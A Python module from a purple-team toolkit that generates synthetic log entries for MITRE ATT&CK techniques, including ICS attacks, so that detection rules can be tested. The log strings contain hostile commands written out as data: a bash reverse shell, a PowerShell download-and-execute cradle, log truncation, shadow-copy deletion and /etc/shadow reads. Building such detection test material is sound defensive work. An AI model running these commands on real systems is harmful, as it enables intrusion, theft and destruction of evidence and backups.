"""
LPAT - Linux Purple Assessment Toolkit
Red Engine: Simulates MITRE ATT&CK techniques and generates realistic log artifacts.
Author: Larry Odeyemi

This module simulates attack techniques in a SAFE manner — no actual exploitation.
It generates realistic log entries that mirror what real attacks would produce,
allowing the Blue Engine to test detection rules against them.
"""

import random
import hashlib
from datetime import datetime, timedelta
from typing import List, Dict, Optional

from attack_model import (
    Technique, TacticID, Severity, AttackResult, LogEntry, AttackChain
)


class RedEngine:
    """Simulates MITRE ATT&CK techniques and generates log artifacts."""

    def __init__(self, seed: int = 42):
        self.rng = random.Random(seed)
        self.base_time = datetime.now().replace(hour=2, minute=15, second=0, microsecond=0)
        self.time_offset = 0

        # Simulated environment data
        self.attacker_ip = "10.0.2.15"
        self.target_ips = ["10.0.1.50", "10.0.1.51", "10.0.1.52", "10.0.1.100"]
        self.ot_ips = ["10.0.3.10", "10.0.3.11", "10.0.3.20", "10.0.3.30"]
        self.usernames = ["jsmith", "admin", "svc_backup", "operator1", "eng_maint"]
        self.hostnames = ["WS-PC01", "SRV-DC01", "SRV-FILE02", "HMI-STATION1", "HIST-SRV01"]

        # Technique simulators mapped by technique ID
        self.simulators = {
            "T1566.001": self._sim_spearphish_attachment,
            "T1566.002": self._sim_spearphish_link,
            "T1078": self._sim_valid_accounts,
            "T1059.001": self._sim_powershell,
            "T1059.004": self._sim_unix_shell,
            "T1053.005": self._sim_scheduled_task,
            "T1136.001": self._sim_create_local_account,
            "T1543.002": self._sim_systemd_service,
            "T1068": self._sim_exploit_privesc,
            "T1548.003": self._sim_sudo_bypass,
            "T1070.001": self._sim_clear_logs,
            "T1562.001": self._sim_disable_security,
            "T1003.008": self._sim_credential_dump_etc_shadow,
            "T1110.001": self._sim_brute_force,
            "T1003.001": self._sim_lsass_dump,
            "T1021.004": self._sim_ssh_lateral,
            "T1021.001": self._sim_rdp_lateral,
            "T1080": self._sim_taint_shared,
            "T1560.001": self._sim_archive_data,
            "T1041": self._sim_exfil_c2,
            "T1048.003": self._sim_exfil_unencrypted,
            "T1486": self._sim_data_encrypted_impact,
            "T1490": self._sim_inhibit_recovery,
            # ICS-specific techniques
            "T0831": self._sim_modbus_write,
            "T0836": self._sim_modify_parameter,
            "T0816": self._sim_device_restart,
            "T0855": self._sim_unauthorized_command,
            "T0821": self._sim_modify_controller_tasking,
            "T0882": self._sim_theft_operational_info,
        }

    def _next_timestamp(self, offset_seconds: int = None) -> str:
        """Generate the next sequential timestamp."""
        if offset_seconds is None:
            offset_seconds = self.rng.randint(5, 120)
        self.time_offset += offset_seconds
        ts = self.base_time + timedelta(seconds=self.time_offset)
        return ts.strftime("%Y-%m-%d %H:%M:%S")

    def _random_hash(self) -> str:
        """Generate a random SHA-256 hash."""
        data = f"{self.rng.random()}{datetime.now()}".encode()
        return hashlib.sha256(data).hexdigest()

    def _random_pid(self) -> int:
        return self.rng.randint(1000, 65535)

    def execute_chain(self, chain: AttackChain, verbose: bool = False) -> List[AttackResult]:
        """Execute an entire attack chain, simulating each technique in sequence."""
        self.time_offset = 0
        results = []

        for technique in chain.techniques:
            result = self.simulate_technique(technique, verbose=verbose)
            results.append(result)

        return results

    def simulate_technique(self, technique: Technique, verbose: bool = False) -> AttackResult:
        """Simulate a single ATT&CK technique and generate log artifacts."""
        simulator = self.simulators.get(technique.id)

        if simulator:
            logs = simulator(technique)
        else:
            logs = self._sim_generic(technique)

        result = AttackResult(
            technique=technique,
            success=True,
            logs_generated=logs,
            description=f"Simulated {technique.id}: {technique.name}",
            timestamp=self._next_timestamp(0)
        )

        if verbose:
            print(f"      [RED] {technique.id} generated {len(logs)} log entries")
            for log in logs:
                print(f"           {log.source}: {log.message[:80]}")

        return result

    # ═══════════════════════════════════════════════════════════
    # INITIAL ACCESS
    # ═══════════════════════════════════════════════════════════

    def _sim_spearphish_attachment(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        filename = self.rng.choice(["invoice_Q4.xlsm", "resume_update.docm", "meeting_notes.pdf.exe", "project_plan.xlsm"])
        file_hash = self._random_hash()

        return [
            LogEntry(
                timestamp=ts, source="email_gateway",
                event_type="email_received", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Suspicious attachment received: {filename} from external sender",
                raw_log=f"{ts} email-gw INFO: msg_id=<{self._random_hash()[:16]}@attacker.com> from=hr-dept@legitimate-company.com to={user}@corp.local subject='Urgent: Updated Invoice' attachment={filename} sha256={file_hash} size=245760 spam_score=2.1",
                metadata={"filename": filename, "hash": file_hash, "user": user}
            ),
            LogEntry(
                timestamp=self._next_timestamp(3), source="endpoint",
                event_type="file_create", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Macro-enabled document opened by {user}",
                raw_log=f"{ts} endpoint {user} FILE_CREATE: path=C:\\Users\\{user}\\Downloads\\{filename} sha256={file_hash} pid={self._random_pid()} parent=outlook.exe",
                metadata={"filename": filename, "user": user, "parent_process": "outlook.exe"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(2), source="process_monitor",
                event_type="process_create", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Child process spawned from Office application",
                raw_log=f"{ts} sysmon EventID=1 ProcessCreate: User={user} Image=C:\\Windows\\System32\\cmd.exe ParentImage=C:\\Program Files\\Microsoft Office\\WINWORD.EXE CommandLine=cmd.exe /c powershell -ep bypass -e {self._random_hash()[:32]} pid={self._random_pid()}",
                metadata={"parent": "WINWORD.EXE", "child": "cmd.exe", "user": user}
            )
        ]

    def _sim_spearphish_link(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        domain = self.rng.choice(["login-portal-secure.com", "document-share-update.net", "corp-sso-verify.org"])

        return [
            LogEntry(
                timestamp=ts, source="proxy_log",
                event_type="url_access", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"User {user} accessed suspicious credential harvesting URL",
                raw_log=f"{ts} proxy CONNECT user={user} src={self.rng.choice(self.target_ips)} dst=https://{domain}/login method=GET status=200 category=phishing",
                metadata={"user": user, "domain": domain}
            ),
            LogEntry(
                timestamp=self._next_timestamp(15), source="dns_log",
                event_type="dns_query", technique_id=tech.id,
                severity=Severity.MEDIUM,
                message=f"DNS query for known phishing domain: {domain}",
                raw_log=f"{ts} dns-resolver query: {domain} A IN from {self.rng.choice(self.target_ips)} -> 185.220.101.{self.rng.randint(1,254)}",
                metadata={"domain": domain, "query_type": "A"}
            )
        ]

    def _sim_valid_accounts(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        src_ip = self.attacker_ip

        return [
            LogEntry(
                timestamp=ts, source="auth.log",
                event_type="authentication_success", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Successful login with compromised credentials from unusual source",
                raw_log=f"{ts} auth.log sshd[{self._random_pid()}]: Accepted password for {user} from {src_ip} port {self.rng.randint(40000,65000)} ssh2",
                metadata={"user": user, "source_ip": src_ip, "method": "password"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(1), source="auth.log",
                event_type="session_open", technique_id=tech.id,
                severity=Severity.MEDIUM,
                message=f"New session opened for {user} from attacker IP",
                raw_log=f"{ts} auth.log systemd-logind[1]: New session 847 of user {user}.",
                metadata={"user": user, "session_id": "847"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # EXECUTION
    # ═══════════════════════════════════════════════════════════

    def _sim_powershell(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        encoded_cmd = self._random_hash()[:48]

        return [
            LogEntry(
                timestamp=ts, source="process_monitor",
                event_type="process_create", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"PowerShell execution with encoded command by {user}",
                raw_log=f"{ts} sysmon EventID=1 ProcessCreate: User={user} Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe CommandLine=powershell.exe -ExecutionPolicy Bypass -NoProfile -EncodedCommand {encoded_cmd} pid={self._random_pid()} ParentImage=cmd.exe",
                metadata={"user": user, "encoded": True, "bypass": True}
            ),
            LogEntry(
                timestamp=self._next_timestamp(1), source="powershell_log",
                event_type="script_block", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Script block logging captured suspicious PowerShell",
                raw_log=f"{ts} powershell ScriptBlock ID={{{self._random_hash()[:8]}}}: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://{self.attacker_ip}:8080/payload.ps1')",
                metadata={"user": user, "download_url": f"http://{self.attacker_ip}:8080/payload.ps1"}
            )
        ]

    def _sim_unix_shell(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="process_create", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Reverse shell established via bash",
                raw_log=f"{ts} syslog {self.rng.choice(self.hostnames)} bash[{self._random_pid()}]: {user} executed: bash -i >& /dev/tcp/{self.attacker_ip}/4444 0>&1",
                metadata={"user": user, "shell_type": "reverse", "c2_ip": self.attacker_ip, "c2_port": 4444}
            ),
            LogEntry(
                timestamp=self._next_timestamp(2), source="network_monitor",
                event_type="connection_established", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Outbound connection to C2 on port 4444",
                raw_log=f"{ts} netmon TCP {self.rng.choice(self.target_ips)}:{self.rng.randint(40000,65000)} -> {self.attacker_ip}:4444 ESTABLISHED pid={self._random_pid()} process=bash",
                metadata={"direction": "outbound", "c2_port": 4444}
            )
        ]

    def _sim_scheduled_task(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="cron_modify", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Suspicious cron job created for persistence",
                raw_log=f"{ts} syslog CRON[{self._random_pid()}]: ({user}) MODIFY: added '*/5 * * * * /tmp/.hidden/beacon.sh' to crontab",
                metadata={"user": user, "schedule": "*/5 * * * *", "command": "/tmp/.hidden/beacon.sh"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # PERSISTENCE
    # ═══════════════════════════════════════════════════════════

    def _sim_create_local_account(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        new_user = self.rng.choice(["svc_update", "backup_admin", "sys_monitor", "maint_svc"])

        return [
            LogEntry(
                timestamp=ts, source="auth.log",
                event_type="account_create", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"New local account '{new_user}' created with elevated privileges",
                raw_log=f"{ts} auth.log useradd[{self._random_pid()}]: new user: name={new_user}, UID=1001, GID=1001, home=/home/{new_user}, shell=/bin/bash",
                metadata={"new_user": new_user, "uid": 1001}
            ),
            LogEntry(
                timestamp=self._next_timestamp(2), source="auth.log",
                event_type="group_modify", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"New account added to sudo group",
                raw_log=f"{ts} auth.log usermod[{self._random_pid()}]: add '{new_user}' to group 'sudo'",
                metadata={"user": new_user, "group": "sudo"}
            )
        ]

    def _sim_systemd_service(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        svc_name = self.rng.choice(["system-update", "network-health", "log-rotate-helper", "hw-monitor"])

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="service_create", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"New systemd service '{svc_name}' created for persistence",
                raw_log=f"{ts} syslog systemd[1]: Created service file /etc/systemd/system/{svc_name}.service ExecStart=/tmp/.cache/{svc_name}.sh Restart=always RestartSec=60",
                metadata={"service": svc_name, "exec_path": f"/tmp/.cache/{svc_name}.sh"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # PRIVILEGE ESCALATION
    # ═══════════════════════════════════════════════════════════

    def _sim_exploit_privesc(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        exploit = self.rng.choice(["CVE-2021-4034 (PwnKit)", "CVE-2023-2640 (GameOver)", "CVE-2024-1086 (nf_tables)"])

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="privilege_escalation", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Kernel exploit attempt detected: {exploit}",
                raw_log=f"{ts} kernel: [{self.rng.randint(1000,9999)}.{self.rng.randint(100,999)}] audit: type=1400 msg=audit({int(datetime.now().timestamp())}): auid={self.rng.randint(1000,1005)} uid=0 gid=0 ses={self.rng.randint(1,100)} exe=\"/tmp/.exploit/{exploit.split('(')[1].rstrip(')')}\" res=success",
                metadata={"exploit": exploit, "user": user, "result": "root"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(1), source="auth.log",
                event_type="uid_change", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"UID changed from {user} to root via exploitation",
                raw_log=f"{ts} auth.log su[{self._random_pid()}]: Successful su for root by {user}",
                metadata={"from_user": user, "to_user": "root"}
            )
        ]

    def _sim_sudo_bypass(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)

        return [
            LogEntry(
                timestamp=ts, source="auth.log",
                event_type="sudo_abuse", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Sudo privilege escalation via misconfigured NOPASSWD",
                raw_log=f"{ts} auth.log sudo[{self._random_pid()}]: {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/vi /etc/shadow",
                metadata={"user": user, "command": "/usr/bin/vi /etc/shadow", "method": "NOPASSWD"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # DEFENSE EVASION
    # ═══════════════════════════════════════════════════════════

    def _sim_clear_logs(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="log_cleared", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message="System logs truncated — evidence tampering detected",
                raw_log=f"{ts} syslog root: truncate -s 0 /var/log/auth.log /var/log/syslog /var/log/wtmp",
                metadata={"files_cleared": ["/var/log/auth.log", "/var/log/syslog", "/var/log/wtmp"]}
            )
        ]

    def _sim_disable_security(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        tool = self.rng.choice(["auditd", "rsyslog", "falcon-sensor", "wazuh-agent", "iptables"])

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="security_disabled", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Security tool '{tool}' stopped by attacker",
                raw_log=f"{ts} syslog systemd[1]: Stopped {tool}.service - triggered by pid={self._random_pid()} user=root",
                metadata={"service": tool, "action": "stopped"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # CREDENTIAL ACCESS
    # ═══════════════════════════════════════════════════════════

    def _sim_credential_dump_etc_shadow(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="file_read", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message="Credential dump: /etc/shadow accessed by non-root process",
                raw_log=f"{ts} audit[{self._random_pid()}]: type=SYSCALL msg=audit({int(datetime.now().timestamp())}): arch=c000003e syscall=257 success=yes exit=3 items=1 ppid={self._random_pid()} pid={self._random_pid()} uid=0 auid=1001 exe=\"/usr/bin/cat\" key=\"shadow_access\" comm=\"cat\" name=\"/etc/shadow\"",
                metadata={"file": "/etc/shadow", "method": "cat"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(3), source="network_monitor",
                event_type="data_transfer", technique_id=tech.id,
                severity=Severity.HIGH,
                message="Shadow file contents exfiltrated via netcat",
                raw_log=f"{ts} netmon TCP {self.rng.choice(self.target_ips)}:{self.rng.randint(40000,65000)} -> {self.attacker_ip}:9999 ESTABLISHED bytes_sent=2048 process=nc",
                metadata={"bytes": 2048, "destination": self.attacker_ip}
            )
        ]

    def _sim_brute_force(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        target_user = self.rng.choice(self.usernames)
        logs = []

        for i in range(7):
            logs.append(LogEntry(
                timestamp=self._next_timestamp(2),
                source="auth.log",
                event_type="authentication_failure",
                technique_id=tech.id,
                severity=Severity.MEDIUM,
                message=f"Failed SSH login attempt {i+1}/7 for {target_user}",
                raw_log=f"{ts} auth.log sshd[{self._random_pid()}]: Failed password for {target_user} from {self.attacker_ip} port {self.rng.randint(40000,65000)} ssh2",
                metadata={"user": target_user, "source_ip": self.attacker_ip, "attempt": i+1}
            ))

        # Final successful login
        logs.append(LogEntry(
            timestamp=self._next_timestamp(3),
            source="auth.log",
            event_type="authentication_success",
            technique_id=tech.id,
            severity=Severity.HIGH,
            message=f"Successful login after {len(logs)} failed attempts — brute force succeeded",
            raw_log=f"{ts} auth.log sshd[{self._random_pid()}]: Accepted password for {target_user} from {self.attacker_ip} port {self.rng.randint(40000,65000)} ssh2",
            metadata={"user": target_user, "source_ip": self.attacker_ip, "brute_force": True}
        ))

        return logs

    def _sim_lsass_dump(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)

        return [
            LogEntry(
                timestamp=ts, source="process_monitor",
                event_type="process_access", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message="LSASS process memory dump detected (credential theft)",
                raw_log=f"{ts} sysmon EventID=10 ProcessAccess: SourceImage=C:\\Temp\\procdump.exe TargetImage=C:\\Windows\\System32\\lsass.exe GrantedAccess=0x1F0FFF User={user}",
                metadata={"tool": "procdump.exe", "target": "lsass.exe", "user": user}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # LATERAL MOVEMENT
    # ═══════════════════════════════════════════════════════════

    def _sim_ssh_lateral(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        src = self.rng.choice(self.target_ips)
        dst = self.rng.choice([ip for ip in self.target_ips if ip != src])

        return [
            LogEntry(
                timestamp=ts, source="auth.log",
                event_type="lateral_ssh", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"SSH lateral movement: {user} from {src} to {dst}",
                raw_log=f"{ts} auth.log sshd[{self._random_pid()}]: Accepted publickey for {user} from {src} port {self.rng.randint(40000,65000)} ssh2: RSA SHA256:{self._random_hash()[:43]}",
                metadata={"user": user, "source": src, "destination": dst, "method": "publickey"}
            )
        ]

    def _sim_rdp_lateral(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        user = self.rng.choice(self.usernames)
        src = self.rng.choice(self.target_ips)
        dst = self.rng.choice([ip for ip in self.target_ips if ip != src])

        return [
            LogEntry(
                timestamp=ts, source="windows_security",
                event_type="lateral_rdp", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"RDP lateral movement: {user} from {src} to {dst}",
                raw_log=f"{ts} Security EventID=4624 LogonType=10 TargetUserName={user} IpAddress={src} WorkstationName={self.rng.choice(self.hostnames)} AuthenticationPackage=Negotiate",
                metadata={"user": user, "source": src, "destination": dst, "logon_type": 10}
            )
        ]

    def _sim_taint_shared(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        share_path = self.rng.choice(["\\\\SRV-FILE02\\shared\\tools", "\\\\SRV-FILE02\\dept\\scripts", "/mnt/nfs/shared/utilities"])
        malicious_file = self.rng.choice(["update_tool.exe", "config_helper.sh", "setup_v2.bat"])

        return [
            LogEntry(
                timestamp=ts, source="file_monitor",
                event_type="file_modify", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Shared content tainted: malicious file placed on network share",
                raw_log=f"{ts} file-integrity WRITE: path={share_path}/{malicious_file} sha256={self._random_hash()} uid=0 size=524288",
                metadata={"share_path": share_path, "file": malicious_file}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # COLLECTION & EXFILTRATION
    # ═══════════════════════════════════════════════════════════

    def _sim_archive_data(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()

        return [
            LogEntry(
                timestamp=ts, source="process_monitor",
                event_type="data_staging", technique_id=tech.id,
                severity=Severity.HIGH,
                message="Data staged for exfiltration: tar archive created in /tmp",
                raw_log=f"{ts} syslog root: tar czf /tmp/.data_export_{self.rng.randint(1000,9999)}.tar.gz /home/ /etc/ /var/log/ --exclude='*.log' 2>/dev/null",
                metadata={"archive_type": "tar.gz", "directories": ["/home/", "/etc/", "/var/log/"]}
            )
        ]

    def _sim_exfil_c2(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        bytes_sent = self.rng.randint(5000000, 50000000)  # 5-50 MB

        return [
            LogEntry(
                timestamp=ts, source="network_monitor",
                event_type="data_exfiltration", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Large data exfiltration over C2 channel ({bytes_sent/1048576:.1f} MB)",
                raw_log=f"{ts} netmon TCP {self.rng.choice(self.target_ips)}:{self.rng.randint(40000,65000)} -> {self.attacker_ip}:443 bytes_sent={bytes_sent} duration=180s process=curl ssl=true",
                metadata={"bytes_sent": bytes_sent, "destination": self.attacker_ip, "protocol": "HTTPS"}
            )
        ]

    def _sim_exfil_unencrypted(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        bytes_sent = self.rng.randint(1000000, 10000000)

        return [
            LogEntry(
                timestamp=ts, source="network_monitor",
                event_type="data_exfiltration", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Data exfiltration over unencrypted channel ({bytes_sent/1048576:.1f} MB via FTP)",
                raw_log=f"{ts} netmon TCP {self.rng.choice(self.target_ips)}:{self.rng.randint(40000,65000)} -> {self.attacker_ip}:21 bytes_sent={bytes_sent} duration=45s process=ftp ssl=false",
                metadata={"bytes_sent": bytes_sent, "destination": self.attacker_ip, "protocol": "FTP", "encrypted": False}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # IMPACT
    # ═══════════════════════════════════════════════════════════

    def _sim_data_encrypted_impact(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        count = self.rng.randint(1200, 5000)

        return [
            LogEntry(
                timestamp=ts, source="file_monitor",
                event_type="mass_file_encrypt", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Ransomware: {count} files encrypted with .locked extension",
                raw_log=f"{ts} file-integrity MASS_RENAME: {count} files renamed to *.locked in /home/ /var/www/ /opt/ entropy_change=high process=/tmp/.payload/crypt.elf pid={self._random_pid()}",
                metadata={"files_encrypted": count, "extension": ".locked", "directories": ["/home/", "/var/www/", "/opt/"]}
            ),
            LogEntry(
                timestamp=self._next_timestamp(5), source="file_monitor",
                event_type="ransom_note", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message="Ransom note dropped: README_DECRYPT.txt",
                raw_log=f"{ts} file-integrity CREATE: /home/README_DECRYPT.txt /var/www/README_DECRYPT.txt sha256={self._random_hash()} content='Your files have been encrypted. Send 2 BTC to...'",
                metadata={"ransom_note": "README_DECRYPT.txt", "demand": "2 BTC"}
            )
        ]

    def _sim_inhibit_recovery(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()

        return [
            LogEntry(
                timestamp=ts, source="process_monitor",
                event_type="recovery_disabled", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message="System recovery inhibited: shadow copies and backups deleted",
                raw_log=f"{ts} sysmon EventID=1 ProcessCreate: Image=vssadmin.exe CommandLine=vssadmin delete shadows /all /quiet pid={self._random_pid()} User=SYSTEM",
                metadata={"action": "delete_shadow_copies", "tool": "vssadmin"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # ICS/OT-SPECIFIC TECHNIQUES
    # ═══════════════════════════════════════════════════════════

    def _sim_modbus_write(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        plc_ip = self.rng.choice(self.ot_ips)
        register = self.rng.randint(40001, 40100)
        old_val = self.rng.randint(100, 500)
        new_val = self.rng.randint(900, 9999)  # Dangerous value

        return [
            LogEntry(
                timestamp=ts, source="ot_network_monitor",
                event_type="modbus_write", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Unauthorized Modbus write to PLC register {register}: {old_val} -> {new_val}",
                raw_log=f"{ts} ot-ids Modbus/TCP WRITE: src={self.attacker_ip} dst={plc_ip} function=0x06 (Write Single Register) register={register} value={new_val} prev_value={old_val} unit_id=1",
                metadata={"plc_ip": plc_ip, "register": register, "old_value": old_val, "new_value": new_val, "protocol": "Modbus/TCP", "function_code": "0x06"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(1), source="ot_network_monitor",
                event_type="safety_alarm", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Safety system alert: parameter exceeds operational limits on PLC {plc_ip}",
                raw_log=f"{ts} safety-monitor ALARM: device={plc_ip} register={register} value={new_val} threshold=800 status=OVER_LIMIT severity=CRITICAL",
                metadata={"plc_ip": plc_ip, "value": new_val, "threshold": 800}
            )
        ]

    def _sim_modify_parameter(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        plc_ip = self.rng.choice(self.ot_ips)
        param = self.rng.choice(["temperature_setpoint", "pressure_limit", "flow_rate_max", "reactor_level"])
        old_val = self.rng.randint(50, 200)
        new_val = self.rng.randint(500, 1500)

        return [
            LogEntry(
                timestamp=ts, source="historian",
                event_type="parameter_change", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Critical parameter modified: {param} changed from {old_val} to {new_val}",
                raw_log=f"{ts} historian PARAM_CHANGE: device={plc_ip} parameter={param} old_value={old_val} new_value={new_val} source=REMOTE user=UNKNOWN session=0x{self._random_hash()[:8]}",
                metadata={"parameter": param, "old_value": old_val, "new_value": new_val, "plc_ip": plc_ip}
            )
        ]

    def _sim_device_restart(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        device_ip = self.rng.choice(self.ot_ips)
        device_name = self.rng.choice(["PLC-REACTOR-01", "PLC-PUMP-03", "RTU-TANK-02", "PLC-VALVE-05"])

        return [
            LogEntry(
                timestamp=ts, source="ot_network_monitor",
                event_type="device_restart", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Unauthorized device restart: {device_name} ({device_ip})",
                raw_log=f"{ts} ot-ids DEVICE_RESTART: src={self.attacker_ip} dst={device_ip} device={device_name} command=COLD_RESTART protocol=Modbus/TCP function=0x08 sub_function=0x01",
                metadata={"device": device_name, "device_ip": device_ip, "restart_type": "COLD_RESTART"}
            ),
            LogEntry(
                timestamp=self._next_timestamp(10), source="ot_network_monitor",
                event_type="device_offline", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Device {device_name} went offline after restart command",
                raw_log=f"{ts} ot-monitor OFFLINE: device={device_name} ip={device_ip} last_seen={ts} status=UNREACHABLE heartbeat_missed=3",
                metadata={"device": device_name, "status": "offline"}
            )
        ]

    def _sim_unauthorized_command(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        plc_ip = self.rng.choice(self.ot_ips)
        command = self.rng.choice(["FORCE_OUTPUT", "DOWNLOAD_PROGRAM", "STOP_CPU", "CLEAR_MEMORY"])

        return [
            LogEntry(
                timestamp=ts, source="ot_network_monitor",
                event_type="unauthorized_command", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"Unauthorized ICS command '{command}' sent to PLC {plc_ip}",
                raw_log=f"{ts} ot-ids UNAUTHORIZED_CMD: src={self.attacker_ip} dst={plc_ip} command={command} protocol=EtherNet/IP session=0x{self._random_hash()[:8]} status=EXECUTED",
                metadata={"command": command, "plc_ip": plc_ip, "protocol": "EtherNet/IP"}
            )
        ]

    def _sim_modify_controller_tasking(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        plc_ip = self.rng.choice(self.ot_ips)

        return [
            LogEntry(
                timestamp=ts, source="ot_network_monitor",
                event_type="program_upload", technique_id=tech.id,
                severity=Severity.CRITICAL,
                message=f"PLC ladder logic modified — unauthorized program download to {plc_ip}",
                raw_log=f"{ts} ot-ids PROGRAM_DOWNLOAD: src={self.attacker_ip} dst={plc_ip} protocol=Modbus/TCP function=0x10 size=4096 checksum={self._random_hash()[:16]} prev_checksum={self._random_hash()[:16]}",
                metadata={"plc_ip": plc_ip, "action": "program_download", "size": 4096}
            )
        ]

    def _sim_theft_operational_info(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()
        target = self.rng.choice(self.ot_ips)

        return [
            LogEntry(
                timestamp=ts, source="ot_network_monitor",
                event_type="data_read", technique_id=tech.id,
                severity=Severity.HIGH,
                message=f"Bulk read of operational data from historian server",
                raw_log=f"{ts} ot-ids BULK_READ: src={self.attacker_ip} dst={target} protocol=Modbus/TCP function=0x03 start_register=0 count=125 requests=50 total_registers=6250",
                metadata={"target": target, "registers_read": 6250, "protocol": "Modbus/TCP"}
            )
        ]

    # ═══════════════════════════════════════════════════════════
    # GENERIC FALLBACK
    # ═══════════════════════════════════════════════════════════

    def _sim_generic(self, tech: Technique) -> List[LogEntry]:
        ts = self._next_timestamp()

        return [
            LogEntry(
                timestamp=ts, source="syslog",
                event_type="generic_activity", technique_id=tech.id,
                severity=tech.severity,
                message=f"Simulated activity for {tech.id}: {tech.name}",
                raw_log=f"{ts} syslog simulation: technique={tech.id} name={tech.name} tactic={tech.tactic.value}",
                metadata={"simulated": True}
            )
        ]
